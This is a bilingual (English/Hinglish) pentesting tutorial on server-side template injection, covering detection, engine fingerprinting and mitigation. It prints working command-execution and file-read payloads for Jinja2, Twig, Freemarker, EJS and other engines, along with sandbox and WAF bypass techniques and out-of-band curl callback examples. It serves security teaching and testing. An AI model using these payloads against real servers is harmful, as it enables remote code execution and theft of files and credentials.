# Server-Side Template Injection (SSTI): Beginner to Advanced (For Cybersecurity Engineers & Web Pentesters)

> **Note:** Yeh document Server-Side Template Injection (SSTI) ko beginner level se lekar advanced cybersecurity, exploitation, aur web pentesting level tak cover karta hai. Har concept, template engines, detection polyglots, engine-specific exploitation, sandbox escape, RCE chains, filter/WAF bypass, aur mitigation isi Markdown file ke andar explain kiya gaya hai.

---

## 1. What is SSTI? (Beginner)

**Server-Side Template Injection (SSTI)** is a vulnerability that occurs when untrusted user input is embedded directly into a server-side template and evaluated by the template engine, allowing attackers to inject template syntax and potentially achieve Remote Code Execution (RCE).

**Simple Example:**
- Application renders greeting: `render_template("Hello " + user_input)`
- Attacker input: `{{7*7}}`
- Template engine evaluates expression: `Hello 49`
- More advanced payloads can read files, execute commands, or access internals.

**Why it matters in Cybersecurity & Pentesting:**
- SSTI often leads directly to Remote Code Execution (RCE).
- Affects modern web frameworks (Flask/Jinja2, Django, Spring, Twig, Smarty, Freemarker, Velocity, EJS, Pug, Handlebars).
- Frequently overlooked because input may not be directly reflected in HTTP response.
- Can bypass WAFs and sandboxes depending on engine and context.

**Hinglish:** SSTI matlab attacker application ke template mein apna code daal deta hai, jise server-side template engine evaluate karta hai. Sahi payload ke saath yeh server pe commands chalane tak le ja sakta hai (RCE).

---

## 2. What is a Template Engine?

A template engine renders dynamic content by combining templates with data.

**Common server-side template engines:**
- **Python:** Jinja2 (Flask), Mako, Tornado, Django Templates
- **PHP:** Twig (Symfony), Smarty, Blade (Laravel), Latte
- **Java:** Freemarker, Velocity, Thymeleaf, JSP EL, Pebble
- **Node.js:** EJS, Pug, Handlebars, Nunjucks, doT
- **Ruby:** ERB, Slim, Haml
- **Go:** `text/template`, `html/template`

**Why templates are risky:**
- Templates often support expressions, function calls, object access.
- Misuse of user input in template strings leads to evaluation of attacker-controlled syntax.
- Some engines allow object traversal and method calls, enabling sandbox escape and RCE.

---

## 3. SSTI vs XSS vs Command Injection

| Vulnerability | Execution Context | Impact |
| :--- | :--- | :--- |
| **SSTI** | Server-side template engine | Often RCE, file read, internal access |
| **XSS** | Client-side browser | Cookie theft, CSRF, client-side actions |
| **Command Injection** | OS shell | RCE directly via shell metacharacters |
| **SQLi** | Database query | Data exfiltration, modification |

**Note:** SSTI is often confused with XSS because payloads look similar (`{{...}}`), but execution is on the server.

---

## 4. Where SSTI Occurs

SSTI commonly appears where user input is concatenated into templates:

- Email/notification templates with user-supplied names/messages
- Profile fields rendered in templates
- Search results, error pages, flash messages
- PDF/report generators
- Custom error pages with user-supplied paths
- URL parameters passed into template rendering
- Multi-language/i18n strings
- Template editors in CMS/admin panels
- API responses rendered via template engines

**Note:** Input reflected in response is not always SSTI; distinguish from XSS.

---

## 5. Detection & Identification Methodology

### 5.1 Step 1 - Basic Expression Probes
Inject mathematical expressions and observe evaluation:
- `{{7*7}}` → `49` (Jinja2, Twig, Nunjucks, Handlebars variations)
- `${7*7}` → `49` (Freemarker, JSP EL, Velocity)
- `<%= 7*7 %>` → `49` (ERB, EJS)
- `#{7*7}` → `49` (Ruby, some engines)
- `{7*7}` → `49` (Smarty)

### 5.2 Step 2 - Polyglot Payloads
Use detection polyglots that work across engines:
```text
${{<%[%'"}}%\.
{{7*'7'}}  (Jinja2 gives 7777777, Twig gives 49)
${7*7}
<%= 7*7 %>
```

### 5.3 Step 3 - Context Analysis
- Identify where input lands (HTML body, attribute, JS, template).
- Check if input is evaluated once or multiple times.
- Check if output is escaped or encoded.

### 5.4 Step 4 - Engine Fingerprinting
Different engines respond differently to expressions:
- `{{7*'7'}}`:
  - Jinja2 → `7777777`
  - Twig → `49`
  - Nunjucks → `49`
- `{{7*7}}`:
  - Jinja2/Twig → `49`
- `${7*7}` → Freemarker, JSP EL, Velocity (if evaluated)
- `<%= 7*7 %>` → ERB, EJS

### 5.5 Step 5 - Confirm with Engine-Specific Probes
Use known engine syntax to confirm and proceed to exploitation.

---

## 6. Engine-Specific Exploitation (Beginner to Advanced)

### 6.1 Jinja2 (Python/Flask)

**Basic probes:**
```jinja2
{{7*7}}
{{config}}
```

**Object traversal (classic):**
```jinja2
{{''.__class__.__mro__[1].__subclasses__()}}
```

**Finding useful subclasses:**
- Look for `subprocess.Popen`, `os._wrap_close`, `warnings.catch_warnings`, etc.
- Use index-based access:
```jinja2
{{''.__class__.__mro__[1].__subclasses__()[X]}}
```

**Executing commands (examples):**
```jinja2
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
{{''.__class__.__mro__[1].__subclasses__()[X].__init__.__globals__['__builtins__']['__import__']('os').popen('id').read()}}
```

**Reading files:**
```jinja2
{{''.__class__.__mro__[1].__subclasses__()[X].__init__.__globals__['__builtins__']['open']('/etc/passwd').read()}}
```

**Bypass filters:**
- `attr` filter: `{{request|attr('application')|attr('__globals__')|attr('__getitem__')('__builtins__')...}}`
- `[]` access instead of dot.
- String concatenation: `'os'` → `'o'+'s'`
- Hex/Unicode escapes.

### 6.2 Twig (PHP/Symfony)

**Basic probes:**
```twig
{{7*7}}
{{7*'7'}}  (returns 49)
```

**Object traversal:**
```twig
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
```

**Modern Twig exploitation (examples):**
```twig
{{['id']|filter('system')}}
{{['id']|map('system')|join}}
```

**File read:**
```twig
{{'/etc/passwd'|file_excerpt(1,30)}}
```

### 6.3 Freemarker (Java)

**Basic probes:**
```freemarker
${7*7}
<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("id") }
```

**Reading files:**
```freemarker
<#assign file="freemarker.template.utility.ObjectConstructor"?new()>${file("java.io.File","/etc/passwd")}
```

### 6.4 Velocity (Java)

**Basic probes:**
```velocity
#set($x=7*7) $x
```

**Command execution:**
```velocity
#set($str=$class.inspect("java.lang.Runtime").type.getRuntime().exec("id"))
```

### 6.5 Spring EL / Thymeleaf (Java)

**Basic probes:**
```text
${7*7}
*{7*7}
__${7*7}__
```

**Advanced:**
- Spring EL can access `T(java.lang.Runtime).getRuntime().exec('id')` in some contexts.
- Thymeleaf `__${...}__` preprocessor expressions.

### 6.6 ERB (Ruby)

**Basic probes:**
```erb
<%= 7*7 %>
```

**Command execution:**
```erb
<%= system('id') %>
```

### 6.7 EJS (Node.js)

**Basic probes:**
```ejs
<%= 7*7 %>
```

**Command execution:**
```ejs
<%= global.process.mainModule.require('child_process').execSync('id') %>
```

### 6.8 Pug (Node.js)

- Pug allows JS evaluation in `#{}` or `!{}` contexts.
- `#{7*7}` or `!{7*7}`.
- Command execution via `process.mainModule.require('child_process').execSync('id')`.

### 6.9 Handlebars (Node.js)

- Basic expressions limited; exploitation often involves prototype access or helper misuse.
- Check for known helper-based RCE payloads.

### 6.10 Smarty (PHP)

**Basic probes:**
```smarty
{$smarty.version}
{7*7}
```

**Command execution:**
```smarty
{php}echo `id`;{/php}
{system('id')}
```

### 6.11 Mako (Python)

**Basic probes:**
```mako
${7*7}
<% import os %>${os.popen('id').read()}
```

---

## 7. Sandbox Escape & Filter Bypass (Advanced)

### 7.1 Sandbox Escape Techniques
- Access `__globals__`, `__builtins__`, `__subclasses__`, `__mro__`, `__class__`.
- Find objects with references to `os`, `subprocess`, `sys`, `importlib`.
- Use `request` object in Flask/Jinja2 (`request.application.__globals__`).
- Use engine-specific utilities (`_self.env` in Twig, `?new()` in Freemarker).

### 7.2 Filter Bypass Techniques
- Avoid blocked keywords using concatenation, encoding, attr filters.
- Use `|attr('__class__')` instead of `.__class__` in Jinja2.
- Use `request|attr('application')` to access Flask app globals.
- Hex/Unicode escapes for strings.
- Use string `.join()` or `+` to build banned words.
- Double evaluation or nested templates if applicable.
- Use different syntax (`{{...}}` vs `{%...%}`).

### 7.3 WAF Bypass
- Encoding (URL, HTML entity, Unicode).
- Chunked/whitespace variations.
- Splitting payloads across multiple parameters if concatenated.
- Content-Type variation (`application/x-www-form-urlencoded` vs JSON).
- Use alternative template syntax or comments.

---

## 8. Blind & Out-of-Band SSTI

- Output may not be reflected; use time-based payloads (`sleep` via engine-specific function calls).
- Use OOB callbacks (DNS/HTTP) via engine functions (e.g., Jinja2 `os.popen('curl ...')`, Twig `system('curl ...')`).
- Use file-based exfil in isolated lab environments only.
- Confirm execution via benign callbacks (e.g., `curl http://collaborator/?x=id`).

---

## 9. Context & Double Evaluation

- **One-pass evaluation:** Payload evaluated once during template render.
- **Double evaluation:** Input evaluated twice (e.g., stored in template then re-rendered); payload must account for escaping/encoding in first pass.
- **Context matters:** Input inside string vs code context changes payload syntax (`{{'...'}}` vs `{{...}}`).

---

## 10. Chaining SSTI

- **SSTI → RCE:** Execute system commands, read files, pivot.
- **SSTI → Internal Network Access:** Use server-side requests to internal services.
- **SSTI → Credential Theft:** Read environment variables, config files.
- **SSTI → Persistence:** Write webshells or cron jobs (only in authorized tests).

---

## 11. False Positives & Verification

- **Mathematical expression reflected but not evaluated:** Response may show input as-is; distinguish reflection vs evaluation.
- **Client-side template evaluation:** Ensure execution occurs server-side (check response timing, server behavior).
- **WAF/Input filtering:** Partial blocking can mimic failure; test encoding variations.
- **Escaped output:** Input evaluated then escaped; check raw response.
- **Different engine context:** Payload valid in one context may fail in another.
- **Confirm with benign callbacks:** Use OOB to confirm execution when output is not visible.

---

## 12. Defense & Mitigation (For Reporting/Remediation)

- **Avoid user input in templates:** Never concatenate user input into template strings.
- **Use template variables:** Pass user input as data, not template code.
- **Sandboxing:** Use sandboxed template engines (e.g., Jinja2 SandboxedEnvironment).
- **Input validation:** Allowlists for user-supplied template content.
- **Restrict template features:** Disable dangerous features (e.g., arbitrary method calls).
- **Least privilege:** Run app with minimal privileges; limit access to sensitive env vars/files.
- **WAF:** Rule-based filtering (defense in depth, not sole control).
- **Monitoring:** Log template rendering anomalies.

---

## 13. SSTI Testing Checklist (For Web Pentesters)

- [ ] Scope and permitted testing confirmed.
- [ ] All input points mapped (params, body, headers, stored fields).
- [ ] Basic expression probes tested (`{{7*7}}`, `${7*7}`, `<%= 7*7 %>`).
- [ ] Polyglot payloads tested.
- [ ] Engine fingerprinting performed.
- [ ] Engine-specific exploitation attempted (safe PoC).
- [ ] Object traversal and sandbox escape tested.
- [ ] Filter/WAF bypass techniques attempted.
- [ ] Blind/OOB detection performed where output not reflected.
- [ ] Context and double evaluation analyzed.
- [ ] Impact assessed (RCE, file read, internal access).
- [ ] False positives filtered and confidence assigned.
- [ ] Findings documented with payloads, evidence, and remediation.

---

## 14. Tools & Practice Labs

| Category | Tools / Resources |
| :--- | :--- |
| Intercept/Proxy | Burp Suite, OWASP ZAP |
| Detection tools | `tplmap` (authorized only), SSTI polyglot lists |
| Out-of-band | Burp Collaborator, Interactsh |
| Payload lists | PayloadsAllTheThings (SSTI), HackTricks SSTI |
| Labs | PortSwigger Web Security Academy (SSTI labs), HackTheBox, TryHackMe, PentesterLab |

### Tool Usage Breakdown

- **`tplmap`:** Automated SSTI detection/exploitation (authorized only).
- **Burp Collaborator / Interactsh:** Confirm blind/OOB execution.
- **Manual payload crafting:** Essential for engine-specific exploitation and sandbox escape.

---

## 15. Final Note

SSTI is a server-side code evaluation vulnerability that often leads directly to RCE. Detection requires careful context analysis and engine fingerprinting. Exploitation depends on understanding the template engine's object model, sandbox, and available functions. Always validate with benign PoCs and respect scope.
